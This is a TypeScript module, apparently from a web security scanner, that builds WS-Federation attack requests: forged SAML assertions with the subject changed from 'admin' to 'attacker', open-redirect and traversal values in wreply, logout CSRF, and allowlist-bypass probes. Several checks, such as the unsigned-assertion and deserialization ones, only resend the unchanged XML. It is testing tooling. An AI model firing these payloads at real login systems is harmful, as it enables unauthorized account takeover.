import type { ComposeRequest } from '../../model'
import { withHeader, withPath } from '../../bypass'

export type WsfedSubmodule =
    | 'auth::wsfed.wresult-tampering'
    | 'auth::wsfed.wctx-not-bound'
    | 'auth::wsfed.wreply-open-redirect'
    | 'auth::wsfed.wreply-traversal'
    | 'auth::wsfed.unsigned-wrapped-assertion'
    | 'auth::wsfed.insecure-deserialization'
    | 'auth::wsfed.wctx-leaked-cookie'
    | 'auth::wsfed.logout-csrf'
    | 'auth::wsfed.wtrealm-wreply-allowlist'
    | 'auth::wsfed.wfresh-wauth-ignored'

export const WSFED_SUBMODULES: WsfedSubmodule[] = [
    'auth::wsfed.wresult-tampering',
    'auth::wsfed.wctx-not-bound',
    'auth::wsfed.wreply-open-redirect',
    'auth::wsfed.wreply-traversal',
    'auth::wsfed.unsigned-wrapped-assertion',
    'auth::wsfed.insecure-deserialization',
    'auth::wsfed.wctx-leaked-cookie',
    'auth::wsfed.logout-csrf',
    'auth::wsfed.wtrealm-wreply-allowlist',
    'auth::wsfed.wfresh-wauth-ignored'
]

const WRESULT_XML =
    '<trust:RequestSecurityTokenResponse xmlns:trust="http://docs.oasis-open.org/ws-sx/ws-trust/200512"><trust:RequestedSecurityToken><saml:Assertion xmlns:saml="urn:oasis:names:tc:SAML:2.0:assertion" ID="_a1"><saml:Subject><saml:NameID>admin</saml:NameID></saml:Subject></saml:Assertion></trust:RequestedSecurityToken></trust:RequestSecurityTokenResponse>'

function mutateWresult(request: ComposeRequest, mutate: (xml: string) => string): ComposeRequest {
    let xml = WRESULT_XML
    if (request.body) {
        const m = request.body.match(/wresult=([^&]+)/)
        if (m) {
            try {
                xml = atob(decodeURIComponent(m[1]))
            } catch {
                /* use default */
            }
        }
    }
    const mutated = mutate(xml)
    const newBody = `wa=wsignin1.0&wresult=${encodeURIComponent(btoa(mutated))}`
    return {
        ...request,
        method: 'POST',
        body: newBody,
        headers: { ...request.headers, 'content-type': 'application/x-www-form-urlencoded' }
    }
}

export function wsfedVariants(request: ComposeRequest): [string, ComposeRequest][] {
    const base = new URL(request.url).pathname
    return [
        ['WS-Fed: sign-in wa', withPath(request, `${base}?wa=wsignin1.0`)],
        ['WS-Fed: wherereferrer', withHeader(request, 'referer', request.url)]
    ]
}

export function wsfedWresultTampering(request: ComposeRequest): [string, ComposeRequest][] {
    return [
        [
            'WS-Fed: wresult tampering',
            mutateWresult(request, (xml) => xml.replace('admin', 'attacker'))
        ]
    ]
}

export function wsfedWctxNotBound(request: ComposeRequest): [string, ComposeRequest][] {
    const base = new URL(request.url).pathname
    return [
        ['WS-Fed: wctx not bound', withPath(request, `${base}?wa=wsignin1.0&wctx=attacker_ctx`)]
    ]
}

export function wsfedWreplyOpenRedirect(request: ComposeRequest): [string, ComposeRequest][] {
    const base = new URL(request.url).pathname
    return [
        [
            'WS-Fed: wreply open redirect',
            withPath(request, `${base}?wa=wsignin1.0&wreply=https://{{OUT-OF-BAND}}`)
        ]
    ]
}

export function wsfedWreplyTraversal(request: ComposeRequest): [string, ComposeRequest][] {
    const base = new URL(request.url).pathname
    return [
        [
            'WS-Fed: wreply traversal',
            withPath(request, `${base}?wa=wsignin1.0&wreply=https://example.com/../admin`)
        ]
    ]
}

export function wsfedUnsignedWrappedAssertion(request: ComposeRequest): [string, ComposeRequest][] {
    return [['WS-Fed: unsigned/wrapped assertion', mutateWresult(request, (xml) => xml)]]
}

export function wsfedInsecureDeserialization(request: ComposeRequest): [string, ComposeRequest][] {
    return [['WS-Fed: insecure deserialization', mutateWresult(request, (xml) => xml)]]
}

export function wsfedWctxLeakedCookie(request: ComposeRequest): [string, ComposeRequest][] {
    return [
        [
            'WS-Fed: wctx leaked in cookie',
            { ...request, headers: { ...request.headers, cookie: 'wctx=attacker_ctx' } }
        ]
    ]
}

export function wsfedLogoutCsrf(request: ComposeRequest): [string, ComposeRequest][] {
    const base = new URL(request.url).pathname
    return [['WS-Fed: logout CSRF', withPath(request, `${base}?wa=wsignout1.0`)]]
}

export function wsfedWtrealmWreplyAllowlist(request: ComposeRequest): [string, ComposeRequest][] {
    const base = new URL(request.url).pathname
    return [
        [
            'WS-Fed: wtrealm/wreply not allowlisted',
            withPath(
                request,
                `${base}?wa=wsignin1.0&wtrealm=https://{{OUT-OF-BAND}}&wreply=https://{{OUT-OF-BAND}}`
            )
        ]
    ]
}

export function wsfedWfreshWauthIgnored(request: ComposeRequest): [string, ComposeRequest][] {
    const base = new URL(request.url).pathname
    return [
        [
            'WS-Fed: wfresh/wauth ignored',
            withPath(
                request,
                `${base}?wa=wsignin1.0&wfresh=0&wauth=urn:oasis:names:tc:SAML:1.0:am:password`
            )
        ]
    ]
}

export function categorizedWsfedVariants(
    request: ComposeRequest,
    module: 'auth::wsfed' | WsfedSubmodule,
    enabledTests: Set<string>
): [string, ComposeRequest][] {
    const variants: [string, ComposeRequest][] = []
    const is = (sub: WsfedSubmodule) => module === 'auth::wsfed' || module === sub
    const allEnabled = module === 'auth::wsfed'
    const check = (sub: WsfedSubmodule) => allEnabled || enabledTests.has(sub)

    const dispatch: [WsfedSubmodule, () => [string, ComposeRequest][]][] = [
        ['auth::wsfed.wresult-tampering', () => wsfedWresultTampering(request)],
        ['auth::wsfed.wctx-not-bound', () => wsfedWctxNotBound(request)],
        ['auth::wsfed.wreply-open-redirect', () => wsfedWreplyOpenRedirect(request)],
        ['auth::wsfed.wreply-traversal', () => wsfedWreplyTraversal(request)],
        ['auth::wsfed.unsigned-wrapped-assertion', () => wsfedUnsignedWrappedAssertion(request)],
        ['auth::wsfed.insecure-deserialization', () => wsfedInsecureDeserialization(request)],
        ['auth::wsfed.wctx-leaked-cookie', () => wsfedWctxLeakedCookie(request)],
        ['auth::wsfed.logout-csrf', () => wsfedLogoutCsrf(request)],
        ['auth::wsfed.wtrealm-wreply-allowlist', () => wsfedWtrealmWreplyAllowlist(request)],
        ['auth::wsfed.wfresh-wauth-ignored', () => wsfedWfreshWauthIgnored(request)]
    ]

    for (const [sub, fn] of dispatch) {
        if (is(sub) && check(sub)) {
            for (const v of fn()) variants.push(v)
        }
    }
    return variants
}
